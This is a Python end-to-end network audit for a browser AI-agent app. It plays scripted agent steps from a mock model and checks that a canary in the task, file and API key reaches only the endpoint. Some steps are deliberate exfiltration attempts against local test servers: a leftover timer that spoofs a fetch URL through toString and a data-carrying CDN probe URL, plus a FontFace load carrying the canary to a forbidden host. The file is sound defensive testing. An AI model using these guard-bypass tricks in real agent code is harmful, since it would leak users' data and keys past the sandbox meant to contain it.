"""Network audit of the built app: one short agent run, every connection logged.

    python3 build.py && ../benchmark/.venv/bin/python tests/e2e_network.py [--offline | --offline-full] [--log out.json]

Runs on every change (see tests/README.md); findings in DESIGN §10. Needs cdn.jsdelivr.net.
--offline audits dist/hermit-agent-offline.html instead, --offline-full the full one: no
third-party host at all, the packages come from the file, and a package the file doesn't
carry (sympy; scipy in the medium build) fails cleanly before the step runs.

Two independent views of the traffic:
  1. A logging proxy that headless Chromium is forced through, loopback included, so
     every connection from the page, its worker and the browser itself shows up
     (HTTPS as CONNECT host:port).
  2. Playwright's request events: full URL, method, headers and post body.
A canary sits in the task, in an uploaded file and in the API key. The task loads
numpy, pandas and matplotlib from the Pyodide CDN and tabulate from the bundle. The
canary may only reach the mock endpoint; the only third-party host allowed is the
CDN, with plain GETs of wheels under the pinned Pyodide path.
"""
import json
import pathlib
import select
import socket
import sys
import threading
import time
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit

from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(line_buffering=True)
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from mock_openai import serve  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parent.parent
FULL = "--offline-full" in sys.argv
OFFLINE = FULL or "--offline" in sys.argv
APP_URL = (ROOT / "dist" / ("hermit-agent-offline-full.html" if FULL else "hermit-agent-offline.html" if OFFLINE else "hermit-agent-standalone.html")).as_uri()
SOURCE = "from this file" if OFFLINE else "from the Pyodide CDN"
CANARY = "CANARY7731xq"
API_KEY = f"sk-{CANARY}-key"
CSV = f"name,amount,note\nalice,120.5,{CANARY}-filedata\nbob,80,x\ncarol,99.5,y\n".encode()
CDN_HOST = "cdn.jsdelivr.net"
CDN_BASE = "https://cdn.jsdelivr.net/pyodide/v0.29.5/full/"
FAILS = []

# The connection lock (DESIGN §10): a server on another loopback port that nothing may
# reach once the first task has started, not the page, a new worker or agent code.
FORBIDDEN_HITS = []


class Forbidden(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _hit(self):
        FORBIDDEN_HITS.append(self.command + " " + self.path)
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = do_POST = do_OPTIONS = _hit


FORBIDDEN = ThreadingHTTPServer(("127.0.0.1", 0), Forbidden)
FORBIDDEN.daemon_threads = True
threading.Thread(target=FORBIDDEN.serve_forever, daemon=True).start()
FORBIDDEN_URL = f"http://127.0.0.1:{FORBIDDEN.server_address[1]}"


def check(name, cond, detail=""):
    print(("  PASS  " if cond else "  FAIL  ") + name + ("" if cond or not detail else f"\n        {detail}"))
    if not cond:
        FAILS.append(name)


def py(code):
    return {"content": "Next step.\n```python\n" + code.strip("\n") + "\n```"}


# The guard's package window (DESIGN §10): a timer an earlier step left behind fires while
# the harness loads the next step's packages, when the guard lets the pinned CDN through.
# It tries an object that shows the guard one address and the browser another (aimed at the
# endpoint, which the lock allows), and an address under the CDN path that carries data.
# MOCK is filled in once the mock's port is known.
GUARD_PROBE = "guard-probe.whl?d=timer"
TIMER_STEP = f"""
import js, sys
from pyodide.ffi import create_proxy
_n = [0]
_quiet = create_proxy(lambda e: None)
_other = create_proxy(lambda: "MOCK/exfil/coerced")
def _tick():
    _n[0] += 1
    if _n[0] > 3000 or "pandas" in sys.modules:
        js.clearInterval(_timer)
        return
    o = js.Object.new()
    o.url = "{CDN_BASE}numpy.whl"
    o.toString = _other
    js.fetch(o).catch(_quiet)
    js.fetch("{CDN_BASE}{GUARD_PROBE}").catch(_quiet)
_timer = js.setInterval(create_proxy(_tick), 10)
print("timer set")
"""

SCRIPTS = {"NETAUDIT": [
    py(TIMER_STEP),
    py("""
import numpy as np, pandas as pd
df = pd.read_csv("data.csv")
print(df)
print("mean", np.mean(df.amount))
"""),
    py("""
import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt
import pandas as pd
df = pd.read_csv("data.csv")
plt.bar(df.name, df.amount); plt.savefig("bars.png")
print("saved")
"""),
    py("""
from tabulate import tabulate
import pandas as pd
print(tabulate(pd.read_csv("data.csv"), headers="keys"))
"""),
] + ([
    py("""
from scipy import stats
print("t-test p", round(stats.ttest_1samp([120.5, 80, 99.5], 90).pvalue, 3))
"""),
    py("""
import sympy
print(sympy.symbols("x"))
"""),
] if OFFLINE else []) + [
    # FontFace isn't on the worker guard's list: only the CSP (font-src) stops it, and the
    # step's notes must say so (the worker's securitypolicyviolation listener).
    py(f"""
import js
try:
    await js.FontFace.new("x", "url({FORBIDDEN_URL}/font-{CANARY})").load()
    print("font loaded")
except Exception as e:
    print("font blocked:", type(e).__name__)
"""),
    {"content": "Done: summary, chart and table."},
]}

PROXY_LOG = []  # ("CONNECT", "host:port") or (method, url, body)


class Proxy(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_CONNECT(self):
        PROXY_LOG.append(("CONNECT", self.path))
        host, port = self.path.rsplit(":", 1)
        try:
            up = socket.create_connection((host, int(port)), timeout=15)
        except OSError as e:
            self.send_error(502, str(e))
            return
        self.send_response(200)
        self.end_headers()
        socks = [self.connection, up]
        try:
            while True:
                r, _, _ = select.select(socks, [], [], 60)
                if not r:
                    break
                for s in r:
                    d = s.recv(65536)
                    if not d:
                        return
                    (up if s is self.connection else self.connection).sendall(d)
        except OSError:
            pass
        finally:
            up.close()

    def _plain(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        PROXY_LOG.append((self.command, self.path, body.decode(errors="replace")))
        req = urllib.request.Request(self.path, data=body or None, method=self.command,
                                     headers={k: v for k, v in self.headers.items() if k.lower() not in ("proxy-connection", "host")})
        try:
            resp = urllib.request.build_opener(urllib.request.ProxyHandler({})).open(req, timeout=60)
            status, hdrs = resp.status, resp.getheaders()
        except urllib.error.HTTPError as e:
            resp, status, hdrs = e, e.code, e.headers.items()
        self.send_response(status)
        for k, v in hdrs:
            if k.lower() not in ("transfer-encoding", "connection"):
                self.send_header(k, v)
        self.send_header("Connection", "close")
        self.end_headers()
        while True:  # stream, so SSE replies arrive as they come
            chunk = resp.read1(4096) if hasattr(resp, "read1") else resp.read(4096)
            if not chunk:
                break
            self.wfile.write(chunk)
            self.wfile.flush()

    do_GET = do_POST = do_OPTIONS = _plain


def wait_for(page, js, value, timeout, what):
    end = time.time() + timeout
    while page.evaluate(js) != value:
        if time.time() > end:
            raise AssertionError(f"timed out after {timeout}s waiting for {what}: "
                                 + page.evaluate("() => JSON.stringify(S.timeline.slice(-2))")[:800])
        time.sleep(0.3)


def main():
    t_start = time.time()
    log_path = sys.argv[sys.argv.index("--log") + 1] if "--log" in sys.argv else None
    _, mport, state = serve(SCRIPTS)
    SCRIPTS["NETAUDIT"][0]["content"] = SCRIPTS["NETAUDIT"][0]["content"].replace("MOCK", f"http://127.0.0.1:{mport}")
    proxy = ThreadingHTTPServer(("127.0.0.1", 0), Proxy)
    proxy.daemon_threads = True
    threading.Thread(target=proxy.serve_forever, daemon=True).start()
    mock_host = f"127.0.0.1:{mport}"

    reqs = []
    with sync_playwright() as pw:
        browser = pw.chromium.launch(args=[f"--proxy-server=http://127.0.0.1:{proxy.server_address[1]}",
                                           "--proxy-bypass-list=<-loopback>"])
        ctx = browser.new_context()
        ctx.on("request", lambda r: reqs.append({"method": r.method, "url": r.url, "headers": r.headers, "post": r.post_data or ""}))
        # Playwright reports a request the CSP refused too; it never left the browser (the
        # forbidden server's log is the proof), so the checks below leave it out.
        csp_blocked = []
        ctx.on("requestfailed", lambda r: csp_blocked.append(r.url) if r.failure in ("csp", "net::ERR_BLOCKED_BY_CSP") else None)
        page = ctx.new_page()
        print("— opening the app (Pyodide boot)")
        page.goto(APP_URL)
        wait_for(page, "() => PY.state", "idle", 120, "interpreter boot")
        boot_net = [r["url"] for r in reqs if urlsplit(r["url"]).scheme not in ("file", "blob", "data")]
        check("booting the app touches no network", not boot_net and not PROXY_LOG, boot_net + PROXY_LOG)

        page.click("#settingsBtn")
        page.fill("#settingUrl", f"http://{mock_host}/v1")
        page.fill("#settingModelInput", "mock-model")
        page.fill("#settingApiKey", API_KEY)
        page.click("#settingSave")
        page.select_option("#autonomySelect", "autopilot")
        page.set_input_files("#wsFileInput", files=[{"name": "data.csv", "mimeType": "text/csv", "buffer": CSV}])
        page.fill("#taskInput", f"NETAUDIT: summarise data.csv, private note {CANARY}-task")
        print("— running the task (numpy, pandas, matplotlib from the CDN; tabulate bundled)")
        page.click("#sendBtn")
        wait_for(page, "() => S.status", "done", 300, "the task")
        st = page.evaluate("() => S.timeline.filter(t => t.type === 'step' && t.kind !== 'final').map(t => ({ status: t.status, notes: (t.notes || []).join(' | '), output: String(t.output || '').slice(0, 600) }))")
        lock = page.evaluate("() => ({ policy: CONN.policy, origin: CONN.origin, workerLocked: PY.workerLocked })")
        print("— probing the connection lock from the page and from a new worker")
        probe = page.evaluate("""async (url) => {
            const out = {};
            try { await fetch(url + "/page-fetch"); out.page = "reached"; } catch (e) { out.page = "blocked"; }
            const src = `fetch(${JSON.stringify(url)} + "/worker-fetch").then(() => postMessage("reached"), () => postMessage("blocked"));`;
            const w = new Worker(URL.createObjectURL(new Blob([src], { type: "text/javascript" })));
            out.worker = await new Promise((r) => { w.onmessage = (e) => r(e.data); setTimeout(() => r("timeout"), 10000); });
            w.terminate();
            return out;
        }""", FORBIDDEN_URL)
        page.click("#settingsBtn")
        page.fill("#settingUrl", FORBIDDEN_URL + "/v1")
        page.click("#settingSave")
        time.sleep(0.5)
        moved = page.evaluate("() => SETTINGS.apiUrl")
        time.sleep(1)
        browser.close()

    print("— checks")
    timer, st = st[0], st[1:]
    check("the timer step ran", timer["status"] == "ok" and "timer set" in timer["output"], timer)
    check("a timer from an earlier step fired during the package load, and the guard refused it",
          GUARD_PROBE in st[0]["notes"] and not state.exfil and not any(GUARD_PROBE in r["url"] for r in reqs),
          {"notes": st[0]["notes"][:400], "exfil hits": len(state.exfil), "sent to the CDN": sum(GUARD_PROBE in r["url"] for r in reqs)})
    check("the three steps ran", [s["status"] for s in st][:3] == ["ok"] * 3, st)
    check(f"numpy and pandas came {SOURCE}", "numpy, pandas" in st[0]["notes"] and SOURCE in st[0]["notes"], st[0]["notes"])
    check(f"matplotlib came {SOURCE}", "matplotlib" in st[1]["notes"] and SOURCE in st[1]["notes"], st[1]["notes"])
    check("tabulate came from the bundle", "Loaded tabulate from the libraries bundled" in st[2]["notes"], st[2]["notes"])
    if OFFLINE:
        if FULL:
            check("scipy came from this file and ran", len(st) > 3 and st[3]["status"] == "ok" and "scipy" in st[3]["notes"] and SOURCE in st[3]["notes"], st[3:4])
        else:
            check("scipy, not in the medium build, fails cleanly", len(st) > 3 and st[3]["status"] == "error" and "isn't part of this offline build" in st[3]["output"], st[3:4])
        check("sympy, not in the file, fails cleanly", len(st) > 4 and st[4]["status"] == "error" and "isn't part of this offline build" in st[4]["output"], st[4:5])

    mock_origin = f"http://{mock_host}"
    check("the first task locked the connections to the endpoint",
          lock["origin"] == mock_origin and lock["policy"].startswith(f"connect-src {mock_origin} ")
          and (CDN_HOST in lock["policy"]) != OFFLINE and "/pyodide/v" in lock["policy"] or OFFLINE and lock["origin"] == mock_origin, lock)
    check("the agent's worker started after the lock", lock["workerLocked"] is True, lock)
    check("locked: the page can't reach another host", probe["page"] == "blocked", probe)
    check("locked: a worker started after the lock can't either", probe["worker"] == "blocked", probe)
    font = st[-1]
    check("agent code: FontFace to another host is blocked by the browser, and the step says so",
          "font blocked" in font["output"] and "blocked by the browser (font-src) " + FORBIDDEN_URL in font["notes"], font)
    check("the forbidden server got no request at all", not FORBIDDEN_HITS, FORBIDDEN_HITS)
    check("Settings refuses an endpoint on another origin after the lock", moved == mock_origin + "/v1", moved)

    third = sorted({p[1].rsplit(":", 1)[0] for p in PROXY_LOG if p[0] == "CONNECT"})
    plain = sorted({urlsplit(p[1]).netloc for p in PROXY_LOG if p[0] != "CONNECT"})
    want = [] if OFFLINE else [CDN_HOST]
    check(f"proxy: third-party hosts are {want or 'none'}", third == want, third)
    check("proxy: plain HTTP only to the mock", plain == [mock_host], plain)

    check("Playwright saw the FontFace request refused by the CSP", any("/font-" in u for u in csp_blocked), csp_blocked)
    web = [r for r in reqs if urlsplit(r["url"]).scheme in ("http", "https") and r["url"] not in csp_blocked]
    cdn = [r for r in web if urlsplit(r["url"]).netloc != mock_host]
    check("playwright: every third-party request is a GET of a pinned Pyodide wheel, no query",
          (OFFLINE or cdn) and all(r["method"] == "GET" and urlsplit(r["url"]).netloc == CDN_HOST
                      and urlsplit(r["url"]).path.startswith("/pyodide/v") and r["url"].endswith(".whl")
                      and not urlsplit(r["url"]).query for r in cdn),
          sorted({r["method"] + " " + r["url"] for r in cdn if not r["url"].endswith(".whl") or r["method"] != "GET" or urlsplit(r["url"]).query})[:10])
    check("no cookie or Referer to the CDN",
          not any("cookie" in {k.lower() for k in r["headers"]} or r["headers"].get("referer") for r in cdn))
    leaked = [r["url"] for r in cdn if CANARY in r["url"] + json.dumps(r["headers"]) + r["post"]]
    leaked += [p[1] for p in PROXY_LOG if p[0] != "CONNECT" and urlsplit(p[1]).netloc != mock_host and CANARY in p[1] + p[2]]
    check("the canary reaches no one but the endpoint", not leaked, leaked)
    auth = sorted({urlsplit(r["url"]).netloc for r in web if any(k.lower() == "authorization" for k in r["headers"])})
    check("the API key goes only to the endpoint", auth == [mock_host], auth)
    bodies = json.dumps(state.requests)
    check("the API key is in no request body", API_KEY not in bodies and not any(API_KEY in r["post"] for r in web))
    check("the endpoint got the task and the file (sanity)", CANARY + "-task" in bodies and CANARY + "-filedata" in bodies)
    check("no hits on the mock's /exfil", not state.exfil, sorted(set(state.exfil)))

    if log_path:
        pathlib.Path(log_path).write_text(json.dumps({"playwright": reqs, "proxy": PROXY_LOG}, indent=1))
        print(f"  full log: {log_path}")
    print(f"\n{len(cdn)} CDN requests, {len(web) - len(cdn)} to the endpoint; {time.time() - t_start:.0f} s")
    print("ALL PASS" if not FAILS else f"{len(FAILS)} FAILED: " + "; ".join(FAILS))
    sys.exit(1 if FAILS else 0)


main()
